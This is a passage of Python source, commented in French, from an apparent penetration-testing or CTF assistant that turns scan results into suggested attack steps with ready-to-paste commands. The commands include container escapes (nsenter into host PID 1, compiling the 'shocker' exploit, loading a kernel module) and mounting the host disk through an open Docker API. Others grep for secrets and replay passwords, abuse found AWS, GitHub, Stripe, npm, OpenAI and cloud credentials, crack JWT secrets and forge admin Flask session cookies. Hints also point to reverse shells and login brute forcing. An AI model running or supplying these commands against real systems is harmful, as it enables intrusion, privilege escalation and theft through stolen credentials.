                   "root sur l'hôte sans autre étape. Plus puissante encore que CAP_SYS_ADMIN.",
                   "uname -r; cat /proc/version   # compile un module (.ko) pour cette version exacte, "
                   "puis insmod module.ko")
        q["ref"] = _CAPS_REF
        out.append(q)
    # CAP_DAC_READ_SEARCH seule (sans CAP_SYS_ADMIN) : lire n'importe quel fichier de l'hôte via
    # open_by_handle_at (exploit « shocker », 2014), sans socket Docker ni disque hôte visible.
    if caps & _CAP_DAC_READ_SEARCH and not (caps & _CAP_SYS_ADMIN or caps & _CAP_SYS_MODULE):
        q = _quest("side:container-shocker", "pivot", "high",
                   "CAP_DAC_READ_SEARCH : lire les fichiers de l'hôte (exploit shocker)",
                   "Cette seule capacité permet de lire n'importe quel fichier de l'hôte (clés SSH, "
                   "/etc/shadow) via open_by_handle_at(), en traversant le bind-mount qui relie le "
                   "conteneur à l'hôte — sans avoir besoin du socket Docker ni d'un disque visible. "
                   "PoC historique (Sebastian Krahmer, 2014), fonctionne si gcc/cc est présent.",
                   "cat > /tmp/shocker.c << 'SHOCKER_EOF'\n" + _SHOCKER_C + "SHOCKER_EOF\n"
                   "cc -Wall -std=c99 -O2 /tmp/shocker.c -o /tmp/shocker -static && /tmp/shocker")
        q["ref"] = _CAPS_REF
        out.append(q)
    # Version vulnérable de runc/containerd lue dans la sonde (CVE d'évasion connues).
    runc_versions = {"runc": v for v in _RUNC_VERSION_LINE_RE.findall(raw)}
    software = [{"name": "runc", "version": v} for v in runc_versions.values()]
    software += [sw for sw in scan_host_software(raw) if sw["name"] == "containerd"]
    for sw in software:
        cve = (_runc_cve(sw["version"]) if sw["name"] == "runc"
               else _containerd_cve(sw["version"]) if sw["name"] == "containerd" else None)
        if cve:
            cve_id, sev, why = cve
            q = _quest(f"side:container-cve-{sw['name']}", "pivot", sev,
                       f"{sw['name']} {sw['version']} vulnérable ({cve_id})", why,
                       f"{sw['name']} --version   # confirme la version avant d'aller plus loin")
            q["ref"] = f"https://nvd.nist.gov/vuln/detail/{cve_id}"
            out.append(q)
    # PID 1 vu depuis le conteneur = celui de l'hôte (systemd/init) : namespace PID partagé (--pid=host).
    pid1 = next(iter(_PID1_RE.findall("\n".join(lines))), "")
    if pid1 in _HOST_INIT:
        q = _quest("side:container-hostpid", "pivot", "high",
                   "Namespace PID partagé avec l'hôte (--pid=host)",
                   f"Le PID 1 vu depuis ce conteneur est « {pid1} », celui de l'hôte : les processus de "
                   "l'hôte sont visibles ici. Avec un accès root dans le conteneur, rejoins les namespaces "
                   "de l'hôte via son PID 1 pour en devenir root (faux positif rare : une image qui lance "
                   "volontairement systemd).",
                   "nsenter --target 1 --mount --uts --ipc --net --pid -- /bin/sh")
        q["ref"] = _NSENTER_REF
        out.append(q)
    # Confinement désactivé : seccomp non filtré ou profil AppArmor « unconfined ».
    seccomp = next(iter(_SECCOMP_RE.findall("\n".join(lines))), "")
    apparmor = next(iter(_APPARMOR_RE.findall("\n".join(lines))), "")
    if seccomp == "0" or apparmor == "unconfined":
        parts = []
        if seccomp == "0":
            parts.append("seccomp désactivé (aucun filtre de syscalls)")
        if apparmor == "unconfined":
            parts.append("AppArmor « unconfined »")
        out.append(_quest("side:container-confinement", "pivot", "medium",
                          "Confinement désactivé (" + ", ".join(parts) + ")",
                          "Lancé avec --security-opt seccomp=unconfined/apparmor=unconfined ou --privileged : "
                          "des syscalls normalement bloqués (mount, ptrace, unshare…) sont disponibles, ce qui "
                          "facilite les techniques d'évasion ci-dessus et l'exploitation d'un éventuel CVE noyau.",
                          "grep Seccomp /proc/self/status; cat /proc/self/attr/current 2>/dev/null"))
    # User namespaces non privilégiés activés : surface d'attaque noyau en plus (CVE-2022-0185, overlayfs…).
    userns = next(iter(_USERNS_RE.findall("\n".join(lines))), "")
    if userns.isdigit() and int(userns) > 0:
        out.append(_quest("side:container-userns", "pivot", "low",
                          "User namespaces non privilégiés activés",
                          f"max_user_namespaces = {userns} : tu peux créer un user namespace sans droits "
                          "particuliers (unshare -rU), ce qui a servi de point d'entrée à plusieurs CVE "
                          "noyau (CVE-2022-0185, overlayfs CVE-2023-0386…). Compare `uname -r` aux CVE "
                          "connues dans l'onglet Recherche d'exploits et CVE.",
                          "uname -r; unshare -rU id"))
    # Montages suspects hors des chemins habituels d'un conteneur : peut-être un bout de l'hôte collé par erreur.
    mounts = [m for m in dict.fromkeys(_MOUNT_RE.findall("\n".join(lines))) if m not in ("/.dockerenv",)]
    if mounts:
        out.append(_quest("side:container-mounts", "pivot", "medium",
                          "Montage(s) hors des chemins habituels du conteneur",
                          "Visible(s) dans /proc/1/mountinfo, en dehors de /proc, /sys, /dev, /run, /tmp, "
                          "/etc : à inspecter, ça peut être un bout du disque de l'hôte collé par erreur "
                          "(configuration, secrets, voire un chemin inscriptible relu par l'hôte) : " +
                          ", ".join(mounts[:5]),
                          "ls -la " + " ".join(shlex.quote(m) for m in mounts[:5])))
    # Orientation : la vraie cible est l'hôte, et quoi faire si rien d'évident ne sort.
    out.append(_quest("side:container", "pivot", "medium", "Tu es dans un conteneur",
                      "La vraie cible est l'hôte. Pas de sortie évidente ? Regarde les variables "
                      "d'environnement (mots de passe), le socket Docker, et joins la passerelle "
                      "(souvent 172.17.0.1) pour atteindre les services de l'hôte.",
                      "ip route | grep default; env | grep -iE 'pass|secret|token|key'"))
    return out


def _extra_quests(state: State) -> list[dict]:
    pv = state.privesc or {}
    raw = pv.get("raw", "")
    if not raw or str(pv.get("os", "linux")).startswith("win"):
        return []
    out = []
    is_root = bool(re.search(r"(?m)^uid=0\(", raw))
    out += _container_quests(raw, pv.get("findings", []))
    for port in sorted(set(_INTERNAL.findall("\n".join(section(raw, "NET")) or raw))):
        if port not in ("22", "80", "443") and len(out) < 8:
            q = _quest(f"side:int:{port}", "pivot", "medium", f"Service interne sur le port {port}",
                       "Écoute seulement en local. Regarde ce que c'est, puis monte un tunnel.",
                       f"curl -s http://127.0.0.1:{port}/ | head")
            q["port"] = int(port)
            out.append(q)
    for line in section(raw, "CRON"):
        m = _CRON_ROOT.match(line)
        script = _cron_script(m.group(1)) if m else None
        if script:
            out.append(_quest(f"side:cron:{script}", "privesc", "medium", f"Tâche cron root : {script}",
                              "Si le script (ou son dossier) est modifiable, root l'exécute pour toi.",
                              f"ls -la {shlex.quote(script)}"))
    if not is_root:
        for path in [p for p in section(raw, "WRITABLE") if p.startswith("/")][:8]:
            out.append(_quest(f"side:write:{path}", "privesc", "high" if path.startswith("/etc/") else "medium",
                              f"Fichier modifiable : {path}",
                              "Cherche qui l'exécute ou le lit avec plus de droits que toi (cron, service, sudo).",
                              f"ls -l {shlex.quote(path)}"))
        if not any(f.get("kind") == "sudo" for f in pv.get("findings", [])):
            out.append(_quest("side:sudo-l", "privesc", "low", "Voir tes droits sudo avec le mot de passe",
                              "La sonde ne peut pas taper le mot de passe : lance la commande toi-même.", "sudo -l"))
        out.append(_quest("side:watch-root", "privesc", "low", "Surveiller ce que root lance tout seul",
                          "Une tâche planifiée peut être invisible dans les fichiers cron. Pendant 70 s, cette commande affiche "
                          "les programmes des autres comptes : vérifie ensuite si tu peux modifier un script qu'ils utilisent.",
                          watch_command()))
        out.append(_quest("side:hunt", "creds", "low", "Chercher des mots de passe dans les fichiers",
                          "Les configurations d'applications en contiennent souvent, et ils sont réutilisés.",
                          _PASSWORD_HUNT))
    return out


def _svc_query(state: State, services: dict, host: str, port) -> str:
    """Produit/version d'un service repéré, pour une recherche searchsploit. `services` : rangés par (hôte, port)."""
    svc = services.get((host, port))
    if svc and svc.product:
        return versions.exploit_query(svc.product, svc.version, svc.extrainfo)
    app = next((a for a in (getattr(state, "webapps", None) or []) if a.host == host and a.port == port), None)
    if app and app.name:
        return versions.exploit_query(app.name, app.version)
    return ""


def _entry_quests(state: State, sig: dict) -> list[dict]:
    """Avant le shell : transformer le lookup NVD et searchsploit en pistes d'entrée concrètes."""
    if sig["shell"]:
        return []
    out = []
    findings = state.findings or []
    services = {(s.host, s.port): s for s in reversed(state.services or [])}      # le premier vu l'emporte
    # 1. CVE repérées par le lookup NVD (la version colle)
    for f in findings:
        if f.source != "cve" or f.confidence not in ("confirmé", "probable", "à vérifier"):
            continue
        where = f.target or f"{f.host}:{f.port}".strip(":") or "la cible"
        strong = f.confidence in ("confirmé", "probable")
        sev = ("high" if strong and (f.kev or (f.score or 0) >= 9) else
               "medium" if strong else "low")
        bits = []
        if f.score:
            bits.append(f"CVSS {f.score:g}")
        if f.kev:
            bits.append("exploitée dans la nature")
        if f.checkable:
            bits.append("vérifiable sans risque (bouton Vérifier)")
        query = _svc_query(state, services, f.host, f.port)
        cmd = f"searchsploit {query}" if query else ""
        q = _quest(f"entry:cve:{f.cve}:{f.host}:{f.port}", "exploit", sev,
                   f"Exploiter {f.cve} sur {where}"[:120],
                   " · ".join(bits) or "Version touchée d'après le NVD.", cmd)
        # searchsploit tourne sur ta machine : avant l'accès il n'y a pas de shell sur la cible
        q.update({"local": True, "cve": f.cve, "host": f.host, "port": f.port,
                  "exploit": f.exploit, "checkable": bool(f.checkable), "ref": f.url or f.exploit})
        out.append(q)
    # 2. PoC trouvés par searchsploit : à récupérer puis lancer
    seen_edb = set()
    for f in findings:
        if f.source != "searchsploit" or not f.edb_id or f.edb_id in seen_edb:
            continue
        seen_edb.add(f.edb_id)
        q = _quest(f"entry:edb:{f.edb_id}", "exploit", "medium", f"PoC : {f.title}"[:120],
                   "Récupère le code, lis-le, puis lance-le avec la cible pré-remplie.",
                   f"searchsploit -m {f.edb_id}")
        q.update({"local": True, "edb_id": f.edb_id, "poc_path": f.poc_path, "ref": f.url})
        out.append(q)
    return out


# Secrets reconnaissables à leur forme (postexploit._PATTERNS) : que faire d'un coup, une fois
# trouvés. `findings_to_creds` range leur kind d'origine dans `source` ("post-exploit : <kind>"),
# pas dans `kind` du Cred (réduit à "mot de passe" / "hash" / "autre") : on le relit depuis là.
# (titre, pourquoi, modèle de commande, sévérité) — commande construite sans .format() : un secret
# qui contient lui-même des accolades ({...}) ne doit pas casser le gabarit.
# Ces commandes se collent dans TON terminal, avec un secret que la cible a pu écrire exprès : tout ce qui
# vient d'elle passe par _sh().
def _sh(value: str) -> str:
    """`value` entre apostrophes, sans caractère de contrôle : le terminal n'y lit jamais une commande."""
    return "'" + re.sub(r"[\x00-\x1f\x7f]", "", str(value)).replace("'", "'\\''") + "'"


def _aws_env(key: str) -> str:
    """Les variables d'une clé AWS. Une clé temporaire (ASIA…) est refusée sans son jeton de session."""
    session = " AWS_SESSION_TOKEN='<JETON_DE_SESSION>'" if key.startswith("ASIA") else ""
    return f"export AWS_ACCESS_KEY_ID={_sh(key)} AWS_SECRET_ACCESS_KEY='<CLE_SECRETE>'{session}"


def _jwt_command(jwt: str) -> str:
    """Le contenu du jeton en clair, puis son secret à casser (base64url, sans « = » : illisible pour « base64 -d »)."""
    body = (jwt.split(".") + [""])[1].replace("-", "+").replace("_", "/")
    return (f"echo {_sh(body + '=' * (-len(body) % 4))} | base64 -d; echo; "
            f"hashcat -m 16500 {_sh(jwt)} /usr/share/wordlists/rockyou.txt")


_SECRET_ADVICE = {
    "Clé AWS": (
        "Utiliser la clé d'accès AWS trouvée",
        "Une clé d'accès (AKIA/ASIA...) ne sert à rien seule : il lui faut sa clé secrète "
        "(aws_secret_access_key), souvent juste à côté dans le même fichier ou les mêmes "
        "variables d'environnement. Les deux en main, vérifie l'identité puis énumère les droits "
        "(buckets S3 publics, rôles IAM assumables, instances EC2).",
        lambda secret, user, target: f"{_aws_env(secret)} && aws sts get-caller-identity",
        "high",
    ),
    "Jeton GitHub": (
        "Utiliser le jeton GitHub trouvé",
        "Vérifie ses droits puis liste les dépôts accessibles : un jeton CI (ghs_) ou un PAT "
        "(ghp_) donne souvent accès à du code privé ou aux secrets Actions.",
        lambda secret, user, target: f"curl -s -H {_sh(f'Authorization: token {secret}')} https://api.github.com/user "
                                      f"&& echo && curl -s -H {_sh(f'Authorization: token {secret}')} "
                                      "https://api.github.com/user/repos",
        "high",
    ),
    "Jeton GitLab": (
        "Utiliser le jeton GitLab trouvé",
        "Vérifie ses droits puis les projets accessibles : les variables CI/CD d'un projet "
        "GitLab cachent souvent d'autres secrets.",
        lambda secret, user, target: f"curl -sk --header {_sh(f'PRIVATE-TOKEN: {secret}')} "
                                      f"https://{target}/api/v4/user",
        "high",
    ),
    "Jeton Slack": (
        "Utiliser le jeton Slack trouvé",
        "auth.test confirme le workspace et les droits du jeton (xoxb = bot, xoxp = "
        "utilisateur) : liste ensuite les canaux et lis les messages, parfois avec d'autres "
        "secrets dedans.",
        lambda secret, user, target: f"curl -s -X POST https://slack.com/api/auth.test "
                                      f"-H {_sh(f'Authorization: Bearer {secret}')}",
        "medium",
    ),
    "Clé Google": (
        "Utiliser la clé API Google trouvée",
        "Une clé API Google (pas un jeton OAuth) ouvre les API activées sur son projet "
        "(Maps, Firebase, YouTube...). Teste-la sur une API courante : une erreur de clé "
        "invalide la distingue d'une simple erreur de quota ou de droits.",
        lambda secret, user, target: "curl -s " + _sh("https://maps.googleapis.com/maps/api/geocode/json"
                                                         f"?address=test&key={secret}"),
        "medium",
    ),
    "Clé API Stripe": (
        "Utiliser la clé API Stripe trouvée",
        "L'API Stripe s'authentifie en Basic Auth avec la clé comme identifiant (pas de mot de "
        "passe). Une clé sk_live_/rk_live_ donne accès à de vraies données de paiement ; une "
        "sk_test_/rk_test_ reste dans le bac à sable.",
        lambda secret, user, target: f"curl -s https://api.stripe.com/v1/charges -u {_sh(f'{secret}:')}",
        "high",
    ),
    "Jeton npm": (
        "Utiliser le jeton npm trouvé",
        "Vérifie à qui appartient le jeton et ses droits : un jeton de publication (pas juste "
        "lecture) permet de publier une version piégée d'un paquet privé de l'organisation.",
        lambda secret, user, target: f"curl -s https://registry.npmjs.org/-/whoami -H {_sh(f'Authorization: Bearer {secret}')}",
        "high",
    ),
    "Jeton JWT": (
        "Décoder et attaquer le jeton JWT trouvé",
        "Décode d'abord les claims (algorithme, expiration, rôle) en base64. Si l'algorithme "
        "est HS256, tente de casser le secret avec hashcat (mode 16500) ; sinon "
        "regarde si « alg: none » est accepté.",
        lambda secret, user, target: _jwt_command(secret),
        "medium",
    ),
    "Clé API OpenAI": (
        "Utiliser la clé API OpenAI trouvée",
        "Vérifie d'abord qu'elle fonctionne en listant les modèles disponibles, puis regarde ce que "
        "le compte y stocke : fichiers uploadés (souvent des données de fine-tuning, parfois le "
        "flag lui-même) et jobs de fine-tuning en cours. Une clé sk-proj-/sk-svcacct-/sk-admin- est "
        "limitée à son projet ; une clé sk- historique peut couvrir tout le compte (facturation "
        "incluse, donc un coût réel à l'abus).",
        lambda secret, user, target: f"curl -s https://api.openai.com/v1/models -H {_sh(f'Authorization: Bearer {secret}')} "
                                      "| head -c 300; echo; "
                                      f"curl -s https://api.openai.com/v1/files -H {_sh(f'Authorization: Bearer {secret}')}; echo; "
                                      f"curl -s https://api.openai.com/v1/fine_tuning/jobs -H {_sh(f'Authorization: Bearer {secret}')}",
        "medium",
    ),
    "Clé privée": (
        "Se connecter avec la clé privée trouvée",
        "Le bouton « SSH 🔑 » d'Identifiants l'écrit dans un fichier aux bons droits et ouvre SSH. À la main : "
        "colle-la dans cle_trouvee, retire ses droits de groupe/autres (sinon SSH la refuse). Si elle est chiffrée, casse sa phrase de passe avec "
        "ssh2john + hashcat/john avant.",
        lambda secret, user, target: f"chmod 600 cle_trouvee && ssh -i cle_trouvee {shlex.quote(f'{user}@{target}')}",
        "high",
    ),
    "URI avec identifiants": (
        "Se connecter avec l'URI trouvée",
        "L'URI porte déjà l'hôte, le port et les identifiants : connecte-toi avec le client du "
        "bon protocole (mongosh, psql, redis-cli -u, mysql --user=... -p, selon son schéma).",
        lambda secret, user, target: f"echo {_sh(secret)}   # mongosh / psql / redis-cli -u / mysql --> adapte selon le schéma",
        "high",
    ),
    "Chaîne de connexion Azure Storage": (
        "Utiliser la chaîne de connexion Azure Storage trouvée",
        "La chaîne entière (AccountName + AccountKey) suffit à lister et télécharger tout le "
        "contenu du compte de stockage : conteneurs blob, partages fichiers, queues, tables.",
        lambda secret, user, target: f"export AZURE_STORAGE_CONNECTION_STRING={_sh(secret)} && az storage container list",
        "high",
    ),
    "Clé de service GCP": (
        "Utiliser le compte de service GCP trouvé",
        "L'email en @*.iam.gserviceaccount.com signale un compte de service : sauvegarde le JSON "
        "complet qui l'entoure (il contient aussi private_key et project_id, souvent juste à côté) "
        "dans un fichier, puis active-le. Un compte de service a parfois des droits larges sur le "
        "projet (jusqu'à owner).",
        lambda secret, user, target: f"# JSON complet du compte de service ({' '.join(secret.split())}) à sauver dans key.json\n"
                                      "gcloud auth activate-service-account --key-file=key.json && gcloud projects list",
        "high",
    ),
    "Clé Flask (SECRET_KEY)": (
        "Forger un cookie de session Flask signé",
        "Avec la SECRET_KEY en clair, flask-unsign fabrique un cookie de session valide avec le "
        "contenu de ton choix (is_admin: True, user: 'admin'...) sans connaître aucun mot de passe. "
        "Colle le cookie signé obtenu à la place de ta session dans le navigateur. Si tu as un "
        "cookie mais pas la clé, c'est l'inverse qu'il faut faire (--unsign avec une wordlist).",
        lambda secret, user, target: "flask-unsign --sign --cookie \"{'logged_in': True, 'is_admin': True}\" "
                                      f"--secret {_sh(secret)}",
        "high",
    ),
}


def _side_quests(state: State) -> list[dict]:
    pv = state.privesc or {}
    is_win = str(pv.get("os", "linux")).startswith("win")
    out = []
    for f in pv.get("findings", []):
        command = _windows_command(f) if is_win else _finding_command(f)
        cat = _windows_cat(f) if is_win else "privesc"
        out.append({"id": f"side:{f.get('kind', '')}:{f.get('title', '')}"[:120], "line": "side",
                    "cat": cat, "title": f.get("title", ""), "why": f.get("why", ""),
                    "status": "todo", "severity": f.get("severity", "medium"),
                    "command": command, "ref": f.get("ref", ""), "auto": False})
    out += _extra_quests(state)
    # Cette machine est elle-même atteinte en passant par une autre : elle voit peut-être un réseau de plus. Pas de
    # commande toute faite : celle d'un premier agent suppose qu'elle joint le LHOST, ce qui est rarement le cas ici.
    if state.via:
        out.append({"id": "side:pivot:double-ligolo", "line": "side", "cat": "pivot", "status": "todo",
                    "severity": "medium", "title": "Pivoter encore plus loin (double pivot ligolo-ng)",
                    "why": f"Cette machine est elle-même atteinte en passant par « {state.via} ». Regarde d'abord si elle voit "
                           "un réseau que ce premier pivot ne voit pas (onglet Pivot, « Réseau interne vu depuis la "
                           f"cible »). Attention : elle ne joint sans doute pas ton IP ({state.lhost or 'LHOST'}) directement, "
                           "donc la commande du premier agent n'y marchera pas telle quelle. La documentation de "
                           "ligolo-ng décrit ce cas.",
                    "command": "", "ref": "https://github.com/nicocha30/ligolo-ng", "auto": False})
    # Chaque mot de passe trouvé : le rejouer sur les comptes de la machine.
    seen = set()
    for c in state.creds:
        secret = (c.secret or "").strip()
        if not secret or c.kind != "mot de passe" or secret in seen:
            continue
        seen.add(secret)
        who, login = c.user or "un compte", shlex.quote(" ".join(c.user.split()) or "root")
        out.append({"id": f"side:cred:{c.user}:{hashlib.sha256(secret.encode()).hexdigest()[:10]}", "line": "side", "cat": "creds",
                    "title": f"Rejouer le mot de passe de {who}", "status": "todo", "severity": "medium",
                    "why": "Les utilisateurs réutilisent leurs mots de passe : teste su et SSH sur chaque compte.",
                    "command": f"su {login}   # ou: ssh {login}@127.0.0.1", "ref": "",
                    "auto": False, "cred_id": c.id})
    # Chaque clé API / jeton / clé privée trouvée (forme reconnue par postexploit._PATTERNS) :
    # quoi en faire tout de suite, pas juste le regarder.
    for c in state.creds:
        secret = (c.secret or "").strip()
        origin = c.source.removeprefix("post-exploit : ") if c.source.startswith("post-exploit : ") else ""
        advice = _SECRET_ADVICE.get(origin)
        if not secret or not advice or secret in seen:
            continue
        seen.add(secret)
        title, why, build_cmd, severity = advice
        out.append({"id": f"side:cred:{origin}:{hashlib.sha256(secret.encode()).hexdigest()[:10]}", "line": "side",
                    "cat": "creds", "title": title, "status": "todo", "severity": severity, "why": why,
                    "command": build_cmd(secret, c.user or "root", state.target), "ref": "",
                    "local": True, "auto": False, "cred_id": c.id})
    # Clé AWS trouvée (ici ou en JS pendant la recon bug bounty) + bucket S3 déjà repéré par
    # cloud_enum : la commande toute prête plutôt que deux infos qui restent séparées. Un bucket
    # déjà confirmé public ne demande aucune clé, donc seuls les autres (protégés/inconnus) comptent.
    aws_key = next((c.user or c.secret for c in state.creds
                    if (c.kind == "clé AWS" or c.source.startswith("post-exploit : Clé AWS")) and (c.user or c.secret)), "")
    if aws_key:
        names = sorted({a["name"] for a in state.cloud_assets
                        if a.get("platform") == "aws" and a.get("name") and a.get("access") != "public"})
        for name in names[:3]:
            out.append({"id": f"side:cred:aws-bucket:{hashlib.sha256(name.encode()).hexdigest()[:10]}", "line": "side",
                        "cat": "creds", "title": f"Lister le bucket S3 « {name} » avec la clé AWS trouvée",
                        "status": "todo", "severity": "high",
                        "why": f"« {name} » a été repéré comme bucket S3 pendant la recon, et une clé AWS a été "
                               "trouvée par ailleurs. Un bucket protégé refuse l'accès anonyme mais peut accepter "
                               "cette clé, avec sa clé secrète.",
                        "command": f"{_aws_env(aws_key)} && aws s3 ls {shlex.quote(f's3://{name}/')} --recursive",
                        "ref": "", "local": True, "auto": False})
    return out


# ── Avant le shell : ce que l'énumération a montré, et quoi essayer ensuite ────

_LOGIN = re.compile(r"(?i)/[\w.-]*(log-?in|sign-?in|admin|auth|wp-login|portal)[\w.-]*(?:[/?]|$)")
_GIT = re.compile(r"(?i)/\.git(?:/|$|\?)")
_WEB_FOUND = ("ffuf", "gobuster", "feroxbuster", "nikto", "urls", "js", "manuel", "nuclei")
_PROBE_NEXT = {
    "lfi": "Lis les fichiers utiles : /etc/passwd pour les comptes, les configurations de l'appli pour les "
           "mots de passe, /home/<user>/.ssh/id_rsa pour une clé.",
    "ssti": "Identifie le moteur ({{7*'7'}} donne 7777777 sur Jinja2, 49 sur Twig), puis cherche sa charge "
            "d'exécution de commandes.",
    "cmd": "Essaie « id », puis lance un listener et envoie un reverse shell par le même paramètre.",
    "xxe": "Relis une clé SSH ou une config sensible avec la même entité. Si rien ne s'affiche, tente "
           "une XXE aveugle : mets l'URL de ton écoute SSRF dans le SYSTEM et regarde si la requête arrive.",
}


def _key(text: str) -> str:
    return hashlib.sha256(text.encode()).hexdigest()[:10]


def _short(url: str) -> str:
    p = urlsplit(url)
    return (p.netloc + (p.path or "/"))[:70]


def _enum(qid: str, severity: str, title: str, why: str, *, tool: str = "", values: dict | None = None,
          request: dict | None = None, goto: str = "") -> dict:
    """Une quête d'énumération : elle ouvre un outil, le Repeater ou un onglet (rien ne part tout seul)."""
    q = _quest(f"enum:{qid}", "enum", severity, title[:120], why, "")
    q.update({"tool": tool, "values": values or {}, "request": request, "goto": goto})
    return q


def vhost_lists(jobs: list[dict]) -> set[str]:
    """Les listes de noms que ffuf-vhosts a déjà passées en entier (nom du fichier)."""
    out = set()
    for job in jobs:
        argv = job.get("argv") or []
        if job.get("tool") == "ffuf-vhosts" and job.get("status") == "done" and "-w" in argv[:-1]:
            out.add(re.split(r"[\\/]", argv[argv.index("-w") + 1])[-1])
    return out


def _vhost_quest(domain: str, tried: set[str]) -> dict | None:
    """Une liste après l'autre : la courte, les noms composés, puis la très grande."""
    compound, huge = wordlists.BY_ID["noms-composes"], wordlists.BY_ID["n0kovo"]
    common = {e["file"] for e in wordlists.CATALOG if e["kind"] == "vhosts"} - {compound["file"], huge["file"]}

    def step(suffix: str, severity: str, title: str, why: str, entry: dict | None = None) -> dict:
        path = entry and (wordlists.locate(entry) or str(wordlists.local_dir() / entry["file"]))
        return _enum(f"vhosts:{domain}{suffix}", severity, f"{title} de {domain}", why, tool="ffuf-vhosts",
                     values={"wordlist_vhosts": path} if path else None)
    if not tried & common:
        return step("", "medium", "Chercher des sous-domaines", "Une box cache souvent une deuxième application sur un autre nom.")
    if compound["file"] not in tried:
        return step(":composes", "medium", "Essayer des noms composés",
                    "La liste courte n'a rien donné. Elle connaît « dev » et « portal », pas « dev-portal ».", compound)
    if huge["file"] not in tried:
        return step(":n0kovo", "low", "Passer une très grande liste de sous-domaines",
                    "3 millions de noms : c'est long, donc à lancer pendant que tu cherches ailleurs.", huge)
    return None


def _enum_quests(state: State, sig: dict, vhosts_tried: set[str]) -> list[dict]:
    if sig["shell"] or sig["probed"] or sig["user_flag"] or sig["root_flag"]:
        return []                                       # déjà dedans : place à l'élévation
    services, findings = state.services or [], state.findings or []
    out = []
    ports = {s.port for s in services}

    # Ce que les tests web ont fait réagir : la piste la plus chaude
    for f in findings:
        test = (f.request or {}).get("test", "")
        if f.source == "verif" and test in _PROBE_NEXT:
            out.append(_enum(f"hit:{_key(f.title)}", "high", f"Exploiter : {f.title}",
                             _PROBE_NEXT[test], request=f.request))
        elif f.source == "upload" and f.url:
            out.append(_enum(f"upload:{_key(f.url)}", "high", f.title,
                             f"{f.detail} Le jeton seul s'affiche ; ajoute ?c=<commande> à l'URL pour en lancer "
                             "une, puis un reverse shell par la même voie.",
                             request={"test": "upload", "method": "GET", "url": f.url, "body": "", "headers": ""}))
        elif f.source == "graphql" and "Introspection" in f.title:
            out.append(_enum(f"graphql:{_key(f.url)}", "medium", f.title,
                             f"Opérations exposées : {f.detail} Essaie une mutation sensible (changePassword, "
                             "isAdmin, resetPassword…) avec les arguments vus ici, dans le Repeater.",
                             request={"method": "POST", "url": f.url, "headers": "Content-Type: application/json",
                                      "body": '{"query": "mutation { }"}'}))
        elif f.source == "graphql" and f.title == "Batching GraphQL accepté":
            out.append(_enum(f"graphql-batch:{_key(f.url)}", "low", f.title,
                             "Empile plusieurs tentatives de connexion dans un seul lot pour contourner une "
                             "limite de tentatives (brute force sur un mot de passe ou un jeton).",
                             request={"method": "POST", "url": f.url, "headers": "Content-Type: application/json",
                                      "body": '[{"query": "mutation { login(user:\\"admin\\", password:\\"a\\") }"}, '
                                              '{"query": "mutation { login(user:\\"admin\\", password:\\"b\\") }"}]'}))

    for f in findings:
        if f.url and _GIT.search(f.url):
            base = f.url[:_GIT.search(f.url).start()]
            out.append(_enum(f"git:{_key(base)}", "high", f"Dépôt .git exposé : {_short(base)}",
                             "Tu peux reconstruire le code source : mots de passe, clés, failles visibles.",
                             tool="git-dumper", values={"url": base}))

    if any(f.source == "arjun" or (f.url and "?" in f.url and parse_qsl(urlsplit(f.url).query)) for f in findings):
        out.append(_enum("params", "medium", "Tester les paramètres trouvés",
                         "Un paramètre est une entrée que le serveur traite : lecture de fichier, template "
                         "ou commande sont les portes d'entrée classiques quand aucune CVE ne colle.",
                         tool="web-probe"))

    seen = set()
    for f in findings:
        if f.source in _WEB_FOUND and f.url and _LOGIN.search(f.url) and f.status != 404:
            page = f.url.split("?")[0]
            if page in seen:
                continue
            seen.add(page)
            out.append(_enum(f"login:{_key(page)}", "medium", f"Page de connexion : {_short(page)}",
                             "Essaie les identifiants par défaut de l'application, puis ceux déjà trouvés. "
                             "Regarde aussi la réponse à un nom d'utilisateur inconnu.",
                             request={"method": "GET", "url": page, "headers": "", "body": ""}))

    for url in (state.urls or [])[:4]:
        if not any(f.source in ("ffuf", "gobuster", "feroxbuster") and f.url.startswith(url.rstrip("/") + "/")
                   for f in findings):
            out.append(_enum(f"dirs:{_key(url)}", "medium", f"Chercher les pages cachées de {_short(url)}",
                             "La page d'accueil ne montre pas tout : panneaux d'admin, sauvegardes, API.",
                             tool="ffuf-dirs", values={"url": url.rstrip("/")}))
    if state.domain and state.urls and not any("vhost" in (h.source or "") for h in state.hostnames):
        if q := _vhost_quest(state.domain, vhosts_tried):
            out.append(q)
    if ports & {139, 445}:
        out.append(_enum("smb", "medium", "Regarder les partages SMB sans identifiant",
                         "Un partage lisible livre souvent le premier mot de passe.", tool="smb-grab",
                         values={"share": "", "user": "", "password": ""}))
    for f in findings:
        if f.source == "snmp" and f.severity == "high":
            out.append(_enum(f"snmp:{_key(f.detail)}", "high", f.title,
                             "Un mot de passe en argument se lit par SNMP : essaie-le sur SSH et les autres services.",
                             goto="creds"))
        elif f.source == "mongo":
            out.append(_enum(f"mongo:{_key(f.detail)}", "high", f.title,
                             "Pas d'identifiant requis : explore les bases avec le client interactif.",
                             tool="mongo-client"))
        elif f.source == "redis":
            out.append(_enum(f"redis:{_key(f.target)}", "high", f.title,
                             "Lis les clés (KEYS *) : on y trouve des sessions et des mots de passe. Regarde aussi où il écrit "
                             "ses fichiers (CONFIG GET dir).", tool="redis-cli"))
        elif f.source == "rsync":
            q = _enum(f"rsync:{_key(f.target)}", "medium", f.title,
                      "Copie son contenu dans le workspace pour le fouiller à tête reposée.",
                      tool="rsync-grab", values={"module": f.target})
            out.append(q)
        elif f.source == "nfs":
            share = f.target
            q = _enum(f"nfs:{_key(share)}", "high" if f.severity == "high" else "medium", f"Monter le partage NFS {share}",
                      "Cherche des clés SSH et des sauvegardes. Si un fichier refuse de se lire, crée un "
                      "utilisateur local avec le même UID que son propriétaire. Une fois monté, "
                      "`chocoscan secrets /mnt/nfs` lit aussi les documents (Word, Excel, PDF).")
            q.update({"local": True, "command": f"sudo mkdir -p /mnt/nfs && sudo mount -t nfs -o nolock "
                                                f"{shlex.quote(f'{f.host}:{share}')} /mnt/nfs"})
            out.append(q)
        elif f.source == "docker":
            q = _enum(f"docker:{_key(f.host)}", "high", f.title,
                      "L'API répond sans mot de passe : monte le disque de l'hôte dans un conteneur pour en "
                      "devenir root (remplace le port s'il n'est pas 2375).")
            q.update({"local": True, "command": f"docker -H tcp://{f.host}:2375 run -v /:/mnt --rm -it "
                                                "alpine chroot /mnt sh"})
            out.append(q)
        elif f.source == "kubelet" and f.severity == "high":
            ns, pod, container = (f.target.split("/", 2) + ["", "", ""])[:3]
